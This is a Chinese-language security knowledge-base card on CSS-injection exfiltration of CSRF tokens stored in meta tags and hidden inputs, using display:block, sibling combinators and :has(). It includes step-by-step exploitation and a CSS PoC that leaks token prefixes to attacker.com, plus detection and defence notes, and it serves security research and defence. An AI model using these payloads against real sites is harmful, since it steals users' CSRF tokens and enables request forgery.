---
id: web-generic-xs-leaks-css-invisible-element-selector-bypass
title: CSS 外带不可见元素：head/meta display:block 重新渲染，type=hidden 用兄弟组合器与 :has 转移触发点
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-invisible-element-selector-bypass
tags:
- web
- css-injection
- xs-leaks
- exfiltration
- meta-tag
- hidden-input
- sibling-selector
- has-selector
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:06:25+08:00'
  notes: 已对照原文4-5节及图01-02核对：head与meta双display block、hidden input用相邻与通用兄弟及has转移触发点、PoC与原文一致；未实测
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-invisible-element-selector-bypass/
draft: false
kb_aliases:
- meta CSRF token 外带
- head display block
- hidden input 外带
- 兄弟组合器外带
- :has 绕过 hidden
---

## 一句话结论

`background-image` 外带要求元素实际被渲染：当秘密在 `meta[name="csrf-token"]` 的 `content` 里时，必须同时把 `head` 和 `meta` 设为 `display:block`（head 默认 `display:none` 会连带屏蔽 meta）；当秘密在 `input[type=hidden]` 里时（`display:block !important` 也无法覆盖），改用相邻兄弟 `+`、通用兄弟 `~` 选中其后的可见兄弟元素，或用 `:has()` 选中包含匹配后代的父元素来承担背景请求，把“元素属性匹配”与“可渲染载体”分离。

## 原理

- 浏览器只为渲染树中的元素加载背景图；`head` 及其子元素默认不渲染，`meta` 即使设置了背景也不会发请求，只有给 `head` 也加 `display:block` 后 meta 才进入渲染。
- `input[type=hidden]` 的不可见性由 type 语义决定，UA 样式优先级使 `display:block !important` 仍无法把它变成可见元素；直接在其上写 `background:url()` 不会有请求。
- **兄弟组合器转移触发点**：CSS 选择器可以“根据前一个元素的状态匹配后面的元素”。`input[type=hidden][name=csrf][value^="a"] + input` 匹配紧跟在“值以 a 开头的 hidden input”之后的可见 input；`~` 则匹配其后任意兄弟。把背景声明写在这个可见兄弟上，命中与否就变成该兄弟是否加载背景图。
- **:has 父节点转移**：`form:has(input[type=hidden][name=csrf][value^="a"])` 匹配包含匹配 input 的 form，把背景挂在可见的 form 上，不要求 hidden input 之后存在特定兄弟，适用性更广。
- 为什么有效：属性选择器是“条件判断”，背景加载是“可观测副作用”；只要把副作用施加到任意可见祖先/兄弟元素，就能绕开目标元素本身不可渲染的限制。

## 触发条件

- 存在 CSS 注入（可写任意样式规则）。
- 秘密位于 `meta` 的 `content` 或 `input[type=hidden]` 的 `value` 等属性中，且可用属性选择器匹配。
- 目标元素之后存在可见兄弟（`+`/`~` 方案），或存在可见父元素且浏览器支持 `:has()`。
- CSP 允许攻击者域名的图片请求（`img-src`/`default-src`）。

## 利用步骤

1. 定位承载秘密的元素与属性（`meta[name=csrf-token]` / `input[type=hidden]`）。
2. meta 场景：注入 `head, meta { display:block; }`，再写 `meta[name="csrf-token"][content^="<候选>"]{background:url(.../<候选>)}`，确认回连。
3. hidden input 场景：
   - 兄弟方案：`input[type=hidden][name=csrf][value^="<候选>"] + input { background:url(.../<候选>) }`（紧邻）或 `~`（任意后续兄弟）。
   - 父节点方案：`form:has(input[type=hidden][name=csrf][value^="<候选>"]){ background:url(.../<候选>) }`。
4. 逐候选重复，收集回连推进前缀，直到还原完整值。
5. 若既无可见兄弟也无可用 :has，可退化为 :valid/pattern + 帧计数等无渲染 oracle。

## PoC

```css
/* meta 中的 CSRF token：head 与 meta 都要可见 */
head, meta { display: block; }
meta[name="csrf-token"][content^="a"] { background: url(https://attacker.com/?q=a); }
meta[name="csrf-token"][content^="b"] { background: url(https://attacker.com/?q=b); }
/* ... */

/* type=hidden：紧邻的可见兄弟承载背景 */
input[type=hidden][name="csrf-token"][value^="a"] + input { background: url(https://attacker.com/?q=a); }

/* type=hidden：任意后续兄弟 */
input[type=hidden][name="csrf-token"][value^="a"] ~ input { background: url(https://attacker.com/?q=a); }

/* type=hidden：父元素 :has 承载背景 */
form:has(input[type=hidden][name="csrf-token"][value^="a"]) { background: url(https://attacker.com/?q=a); }
```

```html
<form action="/action">
  <input type="hidden" name="csrf-token" value="abc123">
  <input name="username"><!-- + 与 ~ 的命中载体 -->
  <input type="submit">
</form>
```

## 变体与关联

- 变体：`:has()` 也可与自定义属性 `var()` 组合——`form:has(...){--v:url(...)}` + `form{background:var(--v,none)}`，便于多规则共存（见 var 回退卡）。
- 变体：秘密在 `select`/`option`/`textarea` 等非 value 属性时，同样可通过兄弟/父节点转移；`:checked` 等状态选择器也可作为条件。
- 关联：`[[web-generic-xs-leaks-css-attribute-selector-exfil]]`（基础属性选择器外带，含 hidden 限制说明）；`[[web-generic-xs-leaks-css-custom-property-var-fallback-exfil]]`（`:has` + var 回退工作流）；`[[web-generic-csrf-rpo-css-selector-side-channel]]`（RPO 组合链中的 token 外带）。
- 边界：`input[type=hidden]` 的 `display:block !important` 无效是浏览器行为；兄弟方案要求目标元素之后恰有可见兄弟；`:has()` 需要较新 Chromium/Safari；CSP 禁止图片外域时无回连。

## 检测与防御

- 检测：CSS 中出现 `head, meta { display:block }`、`[type=hidden]` 后接 `+`/`~` 的规则、`:has(` + `background:url(`；同一页面短时间多轮加载并伴随成批图片请求。
- 防御：CSS 注入防护与输出编码；`img-src`/`default-src` 白名单，`style-src` 限制内联；CSRF token 不放入 meta/hidden 以外的可匹配位置或改用不透明引用；监控异常选择器与回连。
